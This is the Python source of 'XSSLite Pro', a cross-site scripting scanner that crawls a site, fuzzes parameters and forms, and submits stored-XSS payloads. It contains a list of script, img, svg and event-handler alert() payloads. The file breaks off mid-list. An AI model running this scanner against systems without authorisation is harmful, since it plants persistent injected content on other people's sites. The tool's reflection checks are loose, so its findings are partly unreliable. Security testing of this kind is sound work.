#!/usr/bin/env python3
"""
XSSLite Pro - Enhanced XSS Scanner with Stored XSS Detection
Advanced XSS detection with comprehensive crawling, fuzzing, and vulnerability classification
Including: Reflected, Stored, DOM-based, and Blind XSS detection
"""

import requests
import argparse
import sys
import time
import re
import json
import random
import hashlib
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin, urlencode, urlparse, parse_qs, quote, unquote
import urllib3
from collections import defaultdict, deque
import threading

# Disable warnings only if SSL verification is off
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    ORANGE = '\033[38;5;208m'

def print_banner():
    print(f"""
{Colors.CYAN}{Colors.BOLD}
╔══════════════════════════════════════════════════════════╗
║                       XSSLite                            ║
║                  Beginner XSS Scanner                    ║
╚══════════════════════════════════════════════════════════╝
{Colors.RESET}
{Colors.YELLOW}For authorized security testing only!{Colors.RESET}
""")

class XSSScanner:
    def __init__(self, verbose=False, threads=5, cookies=None, auth_url=None,
                 auth_data=None, verify_ssl=True, delay=0, rate_limit=0):
        self.verbose = verbose
        self.threads = threads
        self.verify_ssl = verify_ssl
        self.delay = delay
        self.rate_limit = rate_limit
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })

        # Add cookies if provided
        if cookies:
            self.session.headers.update({'Cookie': cookies})
            for cookie in cookies.split(';'):
                if '=' in cookie:
                    name, value = cookie.strip().split('=', 1)
                    self.session.cookies.set(name, value)
            masked = self._mask_cookie(cookies)
            print(f"{Colors.CYAN}[*] Cookies loaded: {masked}{Colors.RESET}")

        # Authentication
        self.auth_url = auth_url
        self.auth_data = auth_data
        self.is_authenticated = False

        self.visited_urls = set()
        self.vulnerabilities = []
        self.stored_payloads_tracker = {}
        self.lock = threading.Lock()
        self._last_request_time = 0

        # Authenticate if credentials provided
        if auth_url and auth_data:
            self.authenticate()

    def _mask_cookie(self, cookie_str):
        """Mask cookie values for safe display"""
        parts = []
        for part in cookie_str.split(';'):
            if '=' in part:
                name, value = part.strip().split('=', 1)
                masked_val = value[:3] + '***' if len(value) > 3 else '***'
                parts.append(f"{name}={masked_val}")
            else:
                parts.append(part.strip())
        return '; '.join(parts)

    def _throttle(self):
        """Apply rate limiting and delay between requests"""
        if self.delay > 0:
            time.sleep(self.delay)
        if self.rate_limit > 0:
            elapsed = time.time() - self._last_request_time
            min_interval = 1.0 / self.rate_limit
            if elapsed < min_interval:
                time.sleep(min_interval - elapsed)
        self._last_request_time = time.time()

    def authenticate(self):
        """Authenticate with the target application"""
        if not self.auth_url or not self.auth_data:
            return

        try:
            print(f"{Colors.CYAN}[AUTH] Authenticating with {self.auth_url}{Colors.RESET}")

            # Parse auth data
            auth_params = {}
            for param in self.auth_data.split('&'):
                if '=' in param:
                    key, value = param.split('=', 1)
                    auth_params[key] = value

            response = self.session.post(self.auth_url, data=auth_params,
                                         timeout=10, verify=self.verify_ssl,
                                         allow_redirects=True)

            # Check if authentication was successful
            if response.status_code == 200:
                if any(indicator in response.text.lower() for indicator in
                       ['logout', 'welcome', 'dashboard', 'admin', 'success']):
                    self.is_authenticated = True
                    print(f"{Colors.GREEN}[+] Authentication successful{Colors.RESET}")

                    if response.cookies:
                        cookie_str = '; '.join([f"{k}={v[:3]}***" if len(v) > 3 else f"{k}=***"
                                                for k, v in response.cookies.get_dict().items()])
                        print(f"{Colors.CYAN}[*] Session cookies: {cookie_str}{Colors.RESET}")
                else:
                    print(f"{Colors.YELLOW}[!] Authentication may have failed - checking for login page{Colors.RESET}")
                    if 'login' in response.text.lower() or 'password' in response.text.lower():
                        print(f"{Colors.RED}[!] Still on login page - authentication failed{Colors.RESET}")
                    else:
                        self.is_authenticated = True
                        print(f"{Colors.GREEN}[+] Authentication appears successful{Colors.RESET}")
            else:
                print(f"{Colors.RED}[!] Authentication failed with status code: {response.status_code}{Colors.RESET}")

        except requests.exceptions.SSLError as e:
            print(f"{Colors.RED}[!] SSL Error during authentication: {e}{Colors.RESET}")
            print(f"{Colors.YELLOW}[*] Try --no-verify-ssl to disable SSL verification{Colors.RESET}")
        except requests.exceptions.ConnectionError as e:
            print(f"{Colors.RED}[!] Connection error during authentication: {e}{Colors.RESET}")
        except Exception as e:
            print(f"{Colors.RED}[!] Authentication error: {e}{Colors.RESET}")

    def print_status(self, message, color=Colors.BLUE):
        if self.verbose:
            print(f"{color}[*] {message}{Colors.RESET}")

    def print_vuln(self, message, vuln_data=None):
        with self.lock:
            print(f"{Colors.RED}[VULNERABLE] {message}{Colors.RESET}")
            self.vulnerabilities.append({
                'message': message,
                'data': vuln_data
            })

    def print_info(self, message):
        print(f"{Colors.GREEN}[+] {message}{Colors.RESET}")

    def print_warning(self, message):
        print(f"{Colors.YELLOW}[!] {message}{Colors.RESET}")

    # ===== ENHANCED CRAWLER =====
    def crawl_website(self, start_url, max_pages=50, max_depth=3):
        """Advanced crawler that extracts all URLs, forms, and parameters"""
        print(f"\n{Colors.MAGENTA}[CRAWLER] Starting deep crawl: {start_url}{Colors.RESET}")

        domain = urlparse(start_url).netloc
        scheme = urlparse(start_url).scheme
        base_url = f"{scheme}://{domain}"

        queue = deque([(start_url, 0)])
        discovered = {
            'urls': set(),
            'forms': [],
            'parameters': defaultdict(set),
            'endpoints': set(),
            'stored_xss_candidates': []
        }

        while queue and len(discovered['urls']) < max_pages:
            url, depth = queue.popleft()

            if depth > max_depth:
                continue

            if url in self.visited_urls:
                continue

            self.visited_urls.add(url)
            discovered['urls'].add(url)

            try:
                self._throttle()
                response = self.session.get(url, timeout=10, verify=self.verify_ssl)
                soup = bs(response.text, "html.parser")

                # Extract all links
                for link in soup.find_all("a", href=True):
                    href = link["href"]
                    full_url = urljoin(url, href)

                    # Normalize URL
                    parsed = urlparse(full_url)
                    if parsed.netloc == domain:
                        clean_url = parsed._replace(fragment='').geturl()

                        if clean_url not in discovered['urls'] and clean_url not in [u for u, _ in queue]:
                            queue.append((clean_url, depth + 1))

                        if parsed.query:
                            discovered['endpoints'].add(clean_url)
                            params = parse_qs(parsed.query)
                            for param in params.keys():
                                discovered['parameters'][clean_url].add(param)

                # Extract all forms - identify stored XSS candidates
                for form in soup.find_all("form"):
                    form_data = self.extract_form_details(form, url)
                    discovered['forms'].append(form_data)

                    if self.is_stored_xss_form(form_data, soup):
                        discovered['stored_xss_candidates'].append(form_data)
                        self.print_status(f"Found stored XSS candidate form: {form_data['action']}", Colors.MAGENTA)

                # Check if this page displays stored content
                if self.is_stored_content_page(soup):
                    discovered['stored_xss_candidates'].append({'url': url, 'type': 'display_page'})

                # Extract JavaScript endpoints
                for script in soup.find_all("script", src=True):
                    src = script["src"]
                    if src and not src.startswith(('http://', 'https://')):
                        full_src = urljoin(url, src)
                        discovered['endpoints'].add(full_src)

                # Extract AJAX endpoints from inline JavaScript
                script_texts = soup.find_all("script", string=True)
                for script in script_texts:
                    endpoints = self.extract_js_endpoints(script.string, url)
                    discovered['endpoints'].update(endpoints)

                self.print_status(f"Crawled: {url} (Depth: {depth})")

            except requests.exceptions.SSLError as e:
                if self.verbose:
                    self.print_warning(f"SSL Error crawling {url}: {e}")
            except requests.exceptions.ConnectionError as e:
                if self.verbose:
                    self.print_warning(f"Connection error crawling {url}: {e}")
            except requests.exceptions.Timeout:
                if self.verbose:
                    self.print_warning(f"Timeout crawling {url}")
            except Exception as e:
                if self.verbose:
                    self.print_warning(f"Error crawling {url}: {e}")

        self.print_info(f"Crawling complete: {len(discovered['urls'])} URLs, {len(discovered['forms'])} forms, {len(discovered['stored_xss_candidates'])} stored XSS candidates")
        return discovered

    def is_stored_xss_form(self, form_data, soup):
        """Check if a form is likely to be a stored XSS target"""
        action_lower = form_data['action'].lower()

        stored_patterns = [
            'guestbook', 'comment', 'post', 'add', 'create', 'submit',
            'message', 'feedback', 'review', 'xss', 'stored'
        ]

        for pattern in stored_patterns:
            if pattern in action_lower:
                return True

        for inp in form_data['inputs']:
            name = (inp.get('name') or '').lower()
            if any(pattern in name for pattern in ['comment', 'message', 'post', 'content', 'text', 'msg']):
                return True

        if any(inp.get('tag') == 'textarea' for inp in form_data['inputs']):
            return True

        return False

    def is_stored_content_page(self, soup):
        """Check if a page displays stored content"""
        stored_indicators = [
            soup.find_all('div', class_=re.compile(r'(comment|message|post|guestbook)', re.I)),
            soup.find_all('table', class_=re.compile(r'(comment|message|guestbook)', re.I)),
            soup.find_all(id=re.compile(r'(comments|messages|posts)', re.I)),
        ]

        return any(len(indicator) > 0 for indicator in stored_indicators)

    def extract_form_details(self, form, base_url):
        """Extract detailed form information"""
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        enctype = form.get("enctype", "application/x-www-form-urlencoded")

        if not action:
            target_url = base_url
        else:
            target_url = urljoin(base_url, action)

        inputs = []
        for input_tag in form.find_all(["input", "textarea", "select"]):
            input_data = {
                'type': input_tag.get("type", "text"),
                'name': input_tag.get("name"),
                'value': input_tag.get("value", ""),
                'tag': input_tag.name
            }
            if input_data['name']:
                inputs.append(input_data)

        return {
            'action': target_url,
            'method': method,
            'enctype': enctype,
            'inputs': inputs,
            'source_url': base_url
        }

    def extract_js_endpoints(self, js_code, base_url):
        """Extract API endpoints from JavaScript code"""
        endpoints = set()

        if not js_code:
            return endpoints

        patterns = [
            r'fetch\(["\']([^"\']+)["\']\)',
            r'\.ajax\([^)]*url:\s*["\']([^"\']+)["\']',
            r'\.get\(["\']([^"\']+)["\']',
            r'\.post\(["\']([^"\']+)["\']',
            r'XMLHttpRequest\([^)]*["\']([^"\']+)["\']',
            r'axios\.(?:get|post|put|delete)\(["\']([^"\']+)["\']'
        ]

        for pattern in patterns:
            matches = re.findall(pattern, js_code, re.IGNORECASE)
            for match in matches:
                if match and not match.startswith(('http://', 'https://')):
                    full_url = urljoin(base_url, match)
                    endpoints.add(full_url)

        return endpoints

    # ===== STORED XSS DETECTION =====
    def hash_payload(self, payload):
        """Generate a unique hash for tracking payloads"""
        return hashlib.md5(payload.encode()).hexdigest()[:8]

    def generate_unique_marker(self):
        """Generate a unique marker for tracking stored XSS"""
        return f"XSS{uuid.uuid4().hex[:8].upper()}"

    def check_for_stored_xss(self, url_to_check, marker, original_payload):
        """Check if a stored XSS payload appears on a page"""
        try:
            self._throttle()
            response = self.session.get(url_to_check, timeout=10, verify=self.verify_ssl)
            response_text = response.text

            # Check for the marker in the response
            if marker in response_text:
                return True

            # Check for the payload (decoded/encoded variants)
            if original_payload in response_text:
                return True

            # Check for HTML-encoded version
            html_encoded = original_payload.replace('<', '&lt;').replace('>', '&gt;')
            if html_encoded in response_text:
                return True

            # Check URL-encoded version
            url_encoded = quote(original_payload)
            if url_encoded in response_text:
                return True

            return False

        except requests.exceptions.SSLError as e:
            if self.verbose:
                self.print_warning(f"SSL Error checking stored XSS at {url_to_check}: {e}")
            return False
        except requests.exceptions.ConnectionError as e:
            if self.verbose:
                self.print_warning(f"Connection error checking stored XSS at {url_to_check}: {e}")
            return False
        except requests.exceptions.Timeout:
            if self.verbose:
                self.print_warning(f"Timeout checking stored XSS at {url_to_check}")
            return False
        except Exception as e:
            if self.verbose:
                self.print_warning(f"Error checking stored XSS at {url_to_check}: {e}")
            return False

    # ===== ADVANCED FUZZING ENGINE =====
    def fuzz_parameters(self, url, payloads, param_types=None):
        """Advanced parameter fuzzing with context awareness"""
        print(f"\n{Colors.MAGENTA}[FUZZER] Advanced fuzzing: {url}{Colors.RESET}")

        if "?" not in url:
            return []

        base, query = url.split("?", 1)
        params = parse_qs(query)

        results = []

        for param_name, param_values in params.items():
            self.print_status(f"Fuzzing parameter: {param_name}")

            # Determine parameter context
            context = self.detect_param_context(param_name, param_values[0])

            # Select appropriate payloads
            context_payloads = self.get_context_payloads(payloads, context)

            # Test each payload
            for payload in context_payloads[:20]:
                # Test different encoding techniques
                encoded_payloads = [
                    payload,
                    quote(payload),
                    quote(quote(payload)),
                    payload.replace("<", "%3C").replace(">", "%3E"),
                ]

                for encoded_payload in encoded_payloads:
                    test_params = params.copy()
                    test_params[param_name] = [encoded_payload]

                    test_url = f"{base}?{urlencode(test_params, doseq=True)}"

                    try:
                        self._throttle()
                        response = self.session.get(test_url, timeout=5, verify=self.verify_ssl)

                        self.print_status(f"Testing {param_name}={payload[:30]}...")

                        # Advanced detection techniques
                        vuln_type = self.detect_xss_vulnerability(
                            response,
                            payload,
                            encoded_payload,
                            param_name
                        )

                        if vuln_type:
                            result = {
                                'url': test_url,
                                'parameter': param_name,
                                'payload': payload,
                                'type': vuln_type,
                                'context': context,
                                'encoded_as': encoded_payload
                            }
                            results.append(result)
                            self.print_vuln(f"{vuln_type} in {param_name}: {payload[:50]}...", result)
                            break

                    except requests.exceptions.SSLError as e:
                        if self.verbose:
                            self.print_warning(f"SSL Error fuzzing {param_name}: {e}")
                    except requests.exceptions.ConnectionError as e:
                        if self.verbose:
                            self.print_warning(f"Connection error fuzzing {param_name}: {e}")
                    except requests.exceptions.Timeout:
                        if self.verbose:
                            self.print_warning(f"Timeout fuzzing {param_name}")
                    except Exception as e:
                        if self.verbose:
                            self.print_warning(f"Error fuzzing {param_name}: {e}")

        return results

    def detect_param_context(self, param_name, param_value):
        """Detect the context of a parameter"""
        context = "unknown"

        param_lower = param_name.lower()
        if any(keyword in param_lower for keyword in ['search', 'query', 'q', 'keyword']):
            context = "search"
        elif any(keyword in param_lower for keyword in ['name', 'user', 'author']):
            context = "name"
        elif any(keyword in param_lower for keyword in ['email', 'mail']):
            context = "email"
        elif any(keyword in param_lower for keyword in ['url', 'link', 'website']):
            context = "url"
        elif any(keyword in param_lower for keyword in ['id', 'num', 'page']):
            context = "numeric"
        elif any(keyword in param_lower for keyword in ['comment', 'message', 'content']):
            context = "text"

        if re.match(r'^\d+$', str(param_value)):
            context = "numeric"
        elif '@' in str(param_value):
            context = "email"

        return context

    def get_context_payloads(self, payloads, context):
        """Get payloads appropriate for the context"""
        context_payloads = []

        for payload in payloads:
            if context == "search":
                context_payloads.append(payload)
            elif context == "email":
                if '@' in payload or payload.startswith(('javascript:', 'data:')):
                    context_payloads.append(payload)
            elif context == "url":
                if payload.startswith(('javascript:', 'data:', 'http://', 'https://')):
                    context_payloads.append(payload)
            elif context == "numeric":
                if any(char.isdigit() for char in payload):
                    context_payloads.append(payload)
            else:
                context_payloads.append(payload)

        return context_payloads[:50]

    # ===== ENHANCED FORM TESTING WITH STORED XSS =====
    def test_forms(self, forms, payloads, discovered_urls=None, stored_candidates=None):
        """Test forms with advanced techniques including stored XSS"""
        print(f"\n{Colors.MAGENTA}[FORM TESTER] Testing {len(forms)} forms{Colors.RESET}")

        results = []

        stored_forms = [f for f in (stored_candidates or []) if 'action' in f]
        regular_forms = [f for f in forms if f not in stored_forms]

        # Test stored XSS forms first with special handling
        if stored_forms:
            print(f"{Colors.CYAN}[*] Testing {len(stored_forms)} stored XSS candidate forms{Colors.RESET}")
            for form in stored_forms:
                stored_results = self.test_stored_xss_form(form, payloads, discovered_urls)
                with self.lock:
                    results.extend(stored_results)

        # Test regular forms for reflected XSS
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for form in regular_forms:
                future = executor.submit(self.test_single_form_reflected, form, payloads)
                futures.append(future)

            for future in as_completed(futures):
                try:
                    form_results = future.result()
                    with self.lock:
                        results.extend(form_results)
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing form: {e}")

        return results

    def test_stored_xss_form(self, form, payloads, discovered_urls):
        """Test a form specifically for stored XSS vulnerabilities"""
        results = []

        self.print_status(f"Testing stored XSS form: {form['action']}", Colors.MAGENTA)

        stored_payloads = self.get_stored_xss_payloads()

        for input_field in form['inputs']:
            if input_field['type'] in ['hidden', 'submit', 'button', 'file']:
                continue

            field_name = input_field['name']
            self.print_status(f"Testing field for stored XSS: {field_name}")

            for payload_data in stored_payloads[:10]:
                marker = self.generate_unique_marker()

                # Create payload with unique marker
                if isinstance(payload_data, dict):
                    payload = payload_data['payload'].replace('MARKER', marker)
                    detection_method = payload_data.get('detection', 'marker')
                else:
                    payload = payload_data.replace('MARKER', marker)
                    detection_method = 'marker'

                # Prepare form data
                test_data = {}
                for inp in form['inputs']:
                    if inp['name']:
                        if inp['name'] == field_name:
                            test_data[inp['name']] = payload
                        else:
                            if inp['type'] == 'email':
                                test_data[inp['name']] = "test@test.com"
                            elif inp['type'] in ['text', 'search']:
                                test_data[inp['name']] = "test"
                            else:
                                test_data[inp['name']] = inp['value'] or "test"

                try:
                    # Submit the form
                    if form['method'] == 'post':
                        if form['enctype'] == 'multipart/form-data':
                            files = {k: (None, v) for k, v in test_data.items()}
                            response = self.session.post(form['action'], files=files,
                                                         timeout=10, verify=self.verify_ssl)
                        else:
                            response = self.session.post(form['action'], data=test_data,
                                                         timeout=10, verify=self.verify_ssl)
                    else:
                        test_url = f"{form['action']}?{urlencode(test_data)}"
                        response = self.session.get(test_url, timeout=10, verify=self.verify_ssl)

                    # Check if the form submission was successful
                    submission_success = response.status_code == 200 or 'success' in response.text.lower()

                    # Now check for stored XSS in multiple locations
                    checked_urls = set()
                    stored_detected = False

                    # 1. Check the form's action page
                    if self.check_for_stored_xss(form['action'], marker, payload):
                        result = {
                            'form_url': form['action'],
                            'field': field_name,
                            'payload': payload,
                            'type': 'Stored XSS',
                            'method': form['method'],
                            'verification_url': form['action'],
                            'marker': marker
                        }
                        results.append(result)
                        self.print_vuln(f"Stored XSS in form {form['action']} - Field: {field_name} | Payload: {payload[:60]}...", result)
                        stored_detected = True

                    # 2. Check discovered URLs for stored content
                    if not stored_detected and discovered_urls:
                        priority_urls = []
                        other_urls = []

                        for url in discovered_urls:
                            if any(pattern in url.lower() for pattern in ['guestbook', 'comment', 'view', 'post', 'message']):
                                priority_urls.append(url)
                            else:
                                other_urls.append(url)

                        urls_to_check = priority_urls + other_urls

                        for check_url in urls_to_check[:15]:
                            if check_url in checked_urls:
                                continue
                            checked_urls.add(check_url)

                            if self.check_for_stored_xss(check_url, marker, payload):
                                result = {
                                    'form_url': form['action'],
                                    'field': field_name,
                                    'payload': payload,
                                    'type': 'Stored XSS',
                                    'method': form['method'],
                                    'verification_url': check_url,
                                    'marker': marker
                                }
                                results.append(result)
                                self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at {check_url})", result)
                                stored_detected = True
                                break

                    # 3. Check the source page
                    if not stored_detected:
                        source_url = form.get('source_url')
                        if source_url and source_url not in checked_urls:
                            if self.check_for_stored_xss(source_url, marker, payload):
                                result = {
                                    'form_url': form['action'],
                                    'field': field_name,
                                    'payload': payload,
                                    'type': 'Stored XSS',
                                    'method': form['method'],
                                    'verification_url': source_url,
                                    'marker': marker
                                }
                                results.append(result)
                                self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at source page)", result)
                                stored_detected = True

                    # 4. Check common stored XSS display pages
                    if not stored_detected:
                        common_paths = [
                            '/guestbook.php', '/comments.php', '/messages.php',
                            '/view.php', '/posts.php', '/index.php'
                        ]

                        base = urlparse(form['action'])
                        base_url = f"{base.scheme}://{base.netloc}"

                        for path in common_paths:
                            check_url = base_url + path
                            if check_url not in checked_urls:
                                checked_urls.add(check_url)
                                if self.check_for_stored_xss(check_url, marker, payload):
                                    result = {
                                        'form_url': form['action'],
                                        'field': field_name,
                                        'payload': payload,
                                        'type': 'Stored XSS',
                                        'method': form['method'],
                                        'verification_url': check_url,
                                        'marker': marker
                                    }
                                    results.append(result)
                                    self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at {check_url})", result)
                                    stored_detected = True
                                    break

                    if stored_detected:
                        break

                except requests.exceptions.SSLError as e:
                    if self.verbose:
                        self.print_warning(f"SSL Error testing stored XSS field {field_name}: {e}")
                except requests.exceptions.ConnectionError as e:
                    if self.verbose:
                        self.print_warning(f"Connection error testing stored XSS field {field_name}: {e}")
                except requests.exceptions.Timeout:
                    if self.verbose:
                        self.print_warning(f"Timeout testing stored XSS field {field_name}")
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing stored XSS field {field_name}: {e}")

        return results

    def test_single_form_reflected(self, form, payloads):
        """Test a single form for reflected XSS only"""
        results = []

        for input_field in form['inputs']:
            if input_field['type'] in ['hidden', 'submit', 'button']:
                continue

            field_name = input_field['name']

            for payload in payloads[:10]:
                test_data = {}
                for inp in form['inputs']:
                    if inp['name']:
                        if inp['name'] == field_name:
                            test_data[inp['name']] = payload
                        else:
                            test_data[inp['name']] = inp['value'] or "test"

                try:
                    self._throttle()
                    if form['method'] == 'post':
                        response = self.session.post(form['action'], data=test_data,
                                                     timeout=10, verify=self.verify_ssl)
                    else:
                        test_url = f"{form['action']}?{urlencode(test_data)}"
                        response = self.session.get(test_url, timeout=10, verify=self.verify_ssl)

                    # Check for reflected XSS
                    if self.detect_reflected_xss(response.text, payload, payload):
                        result = {
                            'form_url': form['action'],
                            'field': field_name,
                            'payload': payload,
                            'type': 'Reflected XSS',
                            'method': form['method']
                        }
                        results.append(result)
                        self.print_vuln(f"Reflected XSS in form {form['action']} - Field: {field_name}", result)
                        break

                except requests.exceptions.SSLError as e:
                    if self.verbose:
                        self.print_warning(f"SSL Error testing form field {field_name}: {e}")
                except requests.exceptions.ConnectionError as e:
                    if self.verbose:
                        self.print_warning(f"Connection error testing form field {field_name}: {e}")
                except requests.exceptions.Timeout:
                    if self.verbose:
                        self.print_warning(f"Timeout testing form field {field_name}")
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing form field {field_name}: {e}")

        return results

    # ===== ADVANCED VULNERABILITY DETECTION =====
    def detect_xss_vulnerability(self, response, original_payload, submitted_payload, param_name):
        """Advanced XSS vulnerability detection with classification"""

        response_text = response.text

        # Check for reflected XSS
        if self.detect_reflected_xss(response_text, original_payload, submitted_payload):
            return "Reflected XSS"

        # Check for DOM-based XSS indicators
        if self.detect_dom_xss_indicators(response_text, original_payload):
            return "DOM-based XSS (Potential)"

        # Check for stored XSS indicators (requires follow-up)
        if self.detect_stored_xss_indicators(response_text, original_payload):
            return "Stored XSS (Potential)"

        return None

    def detect_reflected_xss(self, response_text, original_payload, submitted_payload):
        """Detect reflected XSS vulnerabilities"""

        # Check if payload appears in response
        if original_payload in response_text:
            return True

        # Check for URL-decoded version
        if '%' in submitted_payload:
            try:
                decoded = unquote(submitted_payload)
                if decoded in response_text:
                    return True
                double_decoded = unquote(decoded)
                if double_decoded in response_text:
                    return True
            except (ValueError, UnicodeDecodeError):
                pass

        # Check for HTML-encoded version
        html_encoded = submitted_payload.replace('<', '&lt;').replace('>', '&gt;')
        if html_encoded in response_text and original_payload != html_encoded:
            return True

        # Check for double HTML encoding
        double_html = html_encoded.replace('<', '&lt;').replace('>', '&gt;')
        if double_html in response_text:
            return True

        # Check for partial reflection - look for key XSS indicators
        xss_indicators = ['alert', 'script', 'onerror', 'onload', 'javascript:', 'eval', 'onfocus']
        for indicator in xss_indicators:
            if indicator in original_payload.lower() and indicator in response_text.lower():
                if '<script' in original_payload.lower() and '<script' in response_text.lower():
                    return True
                if 'alert' in original_payload.lower() and 'alert' in response_text.lower():
                    return True
                if 'javascript:' in original_payload.lower() and 'javascript:' in response_text.lower():
                    return True
                if 'onerror=' in original_payload.lower() and 'onerror=' in response_text.lower():
                    return True
                if 'onload=' in original_payload.lower() and 'onload=' in response_text.lower():
                    return True

        # Check for partial reflection of key words
        words = original_payload.split()
        if len(words) > 1:
            reflected_words = sum(1 for word in words if word in response_text)
            if reflected_words / len(words) > 0.7:
                return True

        return False

    def detect_dom_xss_indicators(self, response_text, payload):
        """Detect potential DOM-based XSS indicators"""

        if not payload:
            return False

        # Look for JavaScript that uses user input
        dom_patterns = [
            r'document\.(?:write|writeln)\s*\([^)]*' + re.escape(payload[:20]),
            r'innerHTML\s*=\s*[^;]*' + re.escape(payload[:20]),
            r'outerHTML\s*=\s*[^;]*' + re.escape(payload[:20]),
            r'eval\s*\([^)]*' + re.escape(payload[:20]),
            r'setTimeout\s*\([^)]*' + re.escape(payload[:20]),
            r'setInterval\s*\([^)]*' + re.escape(payload[:20]),
        ]

        for pattern in dom_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True

        return False

    def detect_stored_xss_indicators(self, response_text, payload):
        """Detect potential stored XSS indicators"""
        stored_patterns = [
            r'<div[^>]*class="[^"]*(?:comment|message|post|content)[^"]*"[^>]*>',
            r'<span[^>]*id="[^"]*(?:comment|message)[^"]*"[^>]*>',
            r'<td[^>]*class="[^"]*data[^"]*"[^>]*>',
        ]

        for pattern in stored_patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match and payload in response_text[match.start():match.start()+500]:
                return True

        return False

    def detect_blind_xss_indicators(self, response_text, payload):
        """Detect potential blind XSS indicators by checking if payload appears in admin/out-of-band sinks"""
        if not payload:
            return False

        # Blind XSS requires the payload to be rendered in a different context (e.g., admin panel)
        # We check if the payload itself is present in the response - if so, it's NOT blind
        if payload in response_text:
            return False

        # Check if any part of the payload's key markers appear in external-facing sinks
        # This is heuristic - true blind XSS requires callback verification
        blind_sinks = [
            # Admin-only comment display areas (common in CMS)
            r'<div[^>]*class="[^"]*admin[^"]*"[^>]*>.*?' + re.escape(payload[:15]),
            r'<div[^>]*id="[^"]*admin[^"]*"[^>]*>.*?' + re.escape(payload[:15]),
            # Email templates that render user input
            r'<table[^>]*class="[^"]*email[^"]*"[^>]*>.*?' + re.escape(payload[:15]),
        ]

        for pattern in blind_sinks:
            if re.search(pattern, response_text, re.IGNORECASE | re.DOTALL):
                return True

        return False

    # ===== PAYLOAD MANAGEMENT =====
    def load_payloads(self, wordlist_file=None):
        """Load and categorize payloads from wordlist"""
        if wordlist_file:
            try:
                with open(wordlist_file, 'r', encoding='utf-8', errors='ignore') as f:
                    payloads = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                self.print_info(f"Loaded {len(payloads)} payloads from {wordlist_file}")
            except FileNotFoundError:
                self.print_warning(f"Wordlist file not found: {wordlist_file}. Using default payloads.")
                payloads = self.get_default_payloads()
            except PermissionError:
                self.print_warning(f"Permission denied reading wordlist: {wordlist_file}. Using default payloads.")
                payloads = self.get_default_payloads()
            except Exception as e:
                self.print_warning(f"Error loading wordlist: {e}. Using default payloads.")
                payloads = self.get_default_payloads()
        else:
            payloads = self.get_default_payloads()
            self.print_info(f"Using {len(payloads)} default payloads")

        # Categorize payloads
        categorized = self.categorize_payloads(payloads)
        return categorized

    def categorize_payloads(self, payloads):
        """Categorize payloads by type"""
        categories = {
            'basic': [],
            'advanced': [],
            'polyglot': [],
            'blind': [],
            'waf_bypass': []
        }

        for payload in payloads:
            payload_lower = payload.lower()

            if any(tag in payload_lower for tag in ['<script>', 'alert(', 'onerror=', 'onload=']):
                if 'polyglot' in payload_lower or len(payload) > 100:
                    categories['polyglot'].append(payload)
                else:
                    categories['basic'].append(payload)
            elif any(tech in payload_lower for tech in ['javascript:', 'data:', 'vbscript:']):
                categories['advanced'].append(payload)
            elif any(indicator in payload_lower for indicator in ['http://', 'https://', '.js']):
                categories['blind'].append(payload)
            elif any(bypass in payload_lower for bypass in ['%00', '\\x00', '/*', '*/', '<<', '>>']):
                categories['waf_bypass'].append(payload)
            else:
                categories['basic'].append(payload)

        all_payloads = []
        for category in categories.values():
            all_payloads.extend(category)

        return all_payloads[:500]

    def get_stored_xss_payloads(self):
        """Get payloads specifically designed for stored XSS testing"""
        return [
            {'payload': "<script>alert('MARKER')</script>", 'detection': 'marker'},
            {'payload': "<img src=x onerror=alert('MARKER')>", 'detection': 'marker'},
            {'payload': "<svg onload=alert('MARKER')>", 'detection': 'marker'},
            {'payload': "<!--MARKER--><script>alert(1)</script>", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onerror=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER<details open ontoggle=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER<video><source onerror=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER{{constructor.constructor('alert(1)')()}}", 'detection': 'marker'},
            {'payload': "MARKER'-alert(1)-'", 'detection': 'marker'},
            {'payload': 'MARKER"-alert(1)-"', 'detection': 'marker'},
            {'payload': "MARKER<script>alert(String.fromCharCode(88,83,83))</script>", 'detection': 'marker'},
            "MARKER-TEST-XSS-STORAGE",
            "MARKER_UNIQUE_IDENTIFIER",
            {'payload': "MARKER<img src=x onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<input onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<select onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<marquee onstart=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<video onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<audio onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<object data=javascript:alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<embed src=javascript:alert(1)>", 'detection': 'marker'},
